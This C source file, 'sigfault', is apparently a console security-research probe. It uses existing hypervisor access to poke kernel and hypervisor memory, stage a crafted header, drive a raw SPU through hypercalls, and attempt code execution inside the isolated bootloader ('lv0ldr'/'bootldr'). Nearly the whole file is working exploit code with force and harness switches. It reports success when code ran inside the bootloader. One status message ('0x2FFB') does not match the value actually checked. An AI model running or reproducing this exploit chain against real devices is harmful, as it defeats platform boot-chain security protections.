// sigfault v1.0.0
//
// Mae'r Cymraeg yn iaith gwreiddiol Cymru
//
// Mae Cymraeg yn diddorol iawn ac mae'r cyfrifiadur wedi siarad yn naturiol
//
// Nadolig Llawen
//
// sagemono 2026
//
// https://sage.derg.lol/2026/sigfault/

#define LV0LDR2 1
#include "probe_common.h"

static int probe_body(void) {
    u64 o1 = 0, o2 = 0, o3 = 0;
    u64 mout[6] = { 0, 0, 0, 0, 0, 0 };
    u64 blk[8]  = { 0, 0, 0, 0, 0, 0, 0, 0 };
    u64 pp[8], c0[8];
    u64 tbl = 0, pg = 0, hdr_real = 0, mo = 0, msz = 0, clen = 0, vas = 0, spu = 0;
    u64 ls = 0, pb = 0, p2 = 0, pv1 = 0, st = 0, stop = 0, t0;

    int i, q, mine = -1, nchg = 0, got = 0, allzero = 1, allones = 1;

    os("\r\n[PROBE] lv0ldr\r\n");
    oflush();

    if (pick_lv1_backend() == BK_NONE) {
        say("no lv1 access: run the exploit package first");
        return 0;
    }

    if (route_install() != 0) {
        say("no multi-output hcalls");
        return 0;
    }

    cp("route slot", g_route_num);

    {
        u64 want = 0x2FFF0ULL;

        for (i = 0; i < 16; i++) {
            u64 a = lv1_peek(0x10100ULL + 16ULL * (u64)i);
            u64 n = lv1_peek(0x10108ULL + 16ULL * (u64)i);
            u64 L;

            if (a == 0 || a >= 0x1000000ULL) continue;

            L = container_len(a);
            cp("  table entry", (u64)i);
            cp("    addr", a);
            cp("    table size", n);
            cp("    container size", L);

            if (L == want && mo == 0) { mo = a; clen = L; }
        }
    }

    if (mo == 0) {
        say("no bootldr 0x2FFF0 container in the loaders table?");
        say("report the entries above; it may need staging from flash instead!"); //
        route_restore();
        return 0;
    }
    
    cp("bootldr addr", mo);
    dump_container(mo, clen);

    if (clen == 0x2FFF0ULL) { //todo : add table to 3.6.5 below
        say("bootldr 0x2FFB: the vulnerable revision");

    } else {
        say("not the vulnerable bootldr revision :(");
#if !FORCE
        say("stopping");
        route_restore();
        return 0;
#else
        say("forced, continuing");
#endif
    }

#if DIAG

    {
        // u64 i, a = 0;
        u64 i, a = 0x373EB0ULL;

        say("DIAG: physical_spe table at 0x373EB0"); // OFFSET
        for (i = 0; i < 8; i++) {
            u64 p = lv1_peek(a + 8ULL * i);
            os("[PROBE]   ["); ohex(i); os("] ptr "); ohex(p);

            if (p >= 0x400000ULL && p < 0x1000000ULL) {
                os("  ctx "); ohex(lv1_peek(p + M_CONTEXT));
                os("  m_ps "); ohex(lv1_peek(p + M_PS));
                os("  priv1 "); ohex(lv1_peek(p + M_PRIV1));

            } else {
                os("  (not a plausible struct pointer...)");
            }
            os("\r\n"); oflush();
        }

        route_restore();
        return 0;
    }

#endif
    tbl = find_spe_table();
    cp("physical_spe table", tbl);
    if (tbl == 0) {
        say("SPE table not found, nothing driven");
        route_restore();
        return 0;
    }

    for (u64 off = 0x400000ULL; off < 0xA00000ULL && pg == 0; off += 0x1000ULL) {
        int clean = 1;
        for (q = 0; q < 512; q++)
            if (kpeek(0x8000000000000000ULL | (off + 8ULL * (u64)q)) != 0) {
                clean = 0;
                break;
            }

        if (clean) pg = off;
    }

    if (pg == 0) {
        say("no clean lv2 page");
        route_restore();
        return 0;
    }

    for (i = 0; i < WRAP_QWORDS; i++)
        kpoke(0x8000000000000000ULL | (pg + 8ULL * (u64)i), g_wrap[i]);
    {
        static const u64 CAND[2] = { 0x01000000ULL, 0x08000000ULL };
        for (i = 0; i < 2; i++) {
            u64 c = CAND[i] + pg;
            if (lv1_peek(c) == g_wrap[0] && lv1_peek(c + 8) == g_wrap[1]) {
                hdr_real = c;
                break;
            }
        }
    }

    cp("header real address", hdr_real);

    if (hdr_real == 0 || (hdr_real & 0x7FULL)) {
        say("staged header not locatable or not 128-aligned");
        route_restore();
        return 0;
    }

    for (i = 0; i < 8; i++) {
        pp[i] = lv1_peek(tbl + 8ULL * (u64)i);
        c0[i] = lv1_peek(pp[i] + M_CONTEXT);
    }

    lb_hcall6o(4, 0, 0, 0, 0, 0, 0, 0, mout);
    vas = mout[0];
    
    for (i = 0; i < 6; i++) mout[i] = 0;
    st = lb_hcall6o(57, 12, 12, 12, 12, 12, vas, 0, mout);

    spu = mout[5];
    cp("construct rc", st);
    cp("spu id", spu);

    if (st != 0) {
        say("construct failed");
        route_restore();
        return 0;
    }

    cp("enable rc", lb_hcall6o(207, spu, 6, 0, 0, 0, 0, 0, mout));

    for (i = 0; i < 8; i++) {
        u64 c1 = lv1_peek(pp[i] + M_CONTEXT);
        if (!c0[i] && c1) { mine = i; nchg++; }
    }

    cp("physical spe", (u64)(s64)mine);
    cp("spes changed", (u64)(s64)nchg);

    if (nchg != 1) {
        say("ambiguous binding, nothing driven");
        lb_hcall6o(54, spu, 0, 0, 0, 0, 0, 0, mout);
        route_restore();
        return 0;
    }

    ls  = lv1_peek(pp[mine] + M_PS);
    pv1 = lv1_peek(pp[mine] + M_PRIV1);
    pb  = ls + 0x40000ULL;
    p2  = ls + 0x60000ULL;

    cp("local store", ls);

    st = rd32(pb + 0x4024ULL);
    cp("status at start", st);

    if (!ls || !pv1 || !status_sane(st)) {
        say("SPU_Status implausible, nothing driven");
        lb_hcall6o(54, spu, 0, 0, 0, 0, 0, 0, mout);
        route_restore();
        return 0;
    }

    hcall6(244, 0, 0, 0, 0, 0, 0, &o1, &o2, &o3);
    
    lv1_poke(pv1 + 0x900ULL, 0);
    lv1_poke(pv1 + 0x150ULL, 0x1ULL);
    lv1_poke(pv1, 0x23ULL);

    cp("mfc_sr1", lv1_peek(pv1));

    lv1_poke(p2 + 0x1128ULL, 0);
    lv1_poke(p2 + 0x4078ULL, 0);

#if HARNESS
    say("HARNESS: null request!");
    wr32(pb + 0x400CULL, 0);
    wr32(pb + 0x400CULL, 0);
#else
    wr32(pb + 0x400CULL, hdr_real >> 32);
    wr32(pb + 0x400CULL, hdr_real & 0xFFFFFFFFULL);
#endif
    wr32(pb + 0x1400CULL, mo >> 32);
    wr32(pb + 0x1C00CULL, mo & 0xFFFFFFFFULL);

    cp("mbox_stat", rd32(pb + 0x4014ULL));
    lv1_poke(p2 + 0x4040ULL, 0x4ULL);

    wr32(pb + 0x401CULL, 3ULL);
    cp("runcntl", rd32(pb + 0x401CULL));

    t0 = lb_tb();

    for (;;) {
        st = rd32(pb + 0x4024ULL);
        if (st & 0x6ULL) break;
        if (lb_tb() - t0 > 400000000ULL) break;
    }

    stop = st >> 16;
    cp("status", st);
    cp("stop code", stop);

    if (stop == STOP_WIN) {
        for (i = 0; i < 8; i++) {
            blk[i] = lv1_peek(ls + 0x3E000ULL + 8ULL * (u64)i);
            if (blk[i] != 0)     allzero = 0;
            if (blk[i] != ~0ULL) allones = 0;
        }

        got = !allzero && !allones;

        cp("block hash", lb_hash(blk, 6));
        cp("version", blk[6] >> 32);
    }

    wr32(pb + 0x401CULL, 0);
    lv1_poke(p2 + 0x3000ULL, 0x1ULL);

    t0 = lb_tb();

    while ((lv1_peek(p2 + 0x3000ULL) & 0x300ULL) != 0x300ULL)
        if (lb_tb() - t0 > 8000000ULL) break;

    lv1_poke(p2 + 0x3000ULL, 0x8000ULL);

    t0 = lb_tb();
    while ((lv1_peek(p2 + 0x3000ULL) & 0x3000000ULL) != 0x3000000ULL)
        if (lb_tb() - t0 > 8000000ULL) break;

    wr32(pb + 0x401CULL, 2ULL);

    t0 = lb_tb();

    for (;;) {
        u64 x = rd32(pb + 0x4024ULL);
        if ((x & 0x81ULL) == 0) break;
        if (lb_tb() - t0 > 16000000ULL) break;
    }

    lv1_poke(p2 + 0x4040ULL, 0);
    lv1_poke(pv1, 0x23ULL);

    hcall6(244, 1, 0, 0, 0, 0, 0, &o1, &o2, &o3);
    lb_hcall6o(54, spu, 0, 0, 0, 0, 0, 0, mout);

    for (q = 0; q < 512; q++)
        kpoke(0x8000000000000000ULL | (pg + 8ULL * (u64)q), 0);

    route_restore();

#if HARNESS
    if (stop == STOP_FIXED && (st & 0x6ULL)) {
        say("HARNESS PASS");
    } else if (st & 0x6ULL) {
        say("HARNESS: stopped, unexpected code");
    } else {
        say("HARNESS FAIL: no stop");
    }
    (void)got; (void)allzero; (void)allones;
#else
    if (got) {

        char txt[0x41];
        for (i = 0; i < 8; i++)
            for (q = 0; q < 8; q++) {
                unsigned char c = (unsigned char)(blk[i] >> (56 - 8 * q));
                txt[i * 8 + q] = (c >= 0x20 && c < 0x7F) ? (char)c : '.';
            }

        txt[0x40] = 0;
        say("*** CAPTURED: code ran inside bootldr ***");

        os("[PROBE] banner: "); os(txt); os("\r\n"); oflush();

        cp("block hash", lb_hash(blk, 8));

    } else if (stop == STOP_WIN) {
        say("stop 0x36D5 but no data at 0x3E000");
    } else if (stop == STOP_FIXED) {
        say("stop 0x20: header refused before the walk");
    } else if (st & 0x6ULL) {
        say("unexpected stop code: report status and stop code above");
    } else {
        say("no stop inside the timeout; SPE given up");
    }
#endif
    oflush();
    return 0;
}

int main(void) {
    int rc = probe_body();

    oflush();
#ifdef WITH_SCREEN

    screen_run("lv0ldr.2 boot-path probe v1");
#endif
    return rc;
}
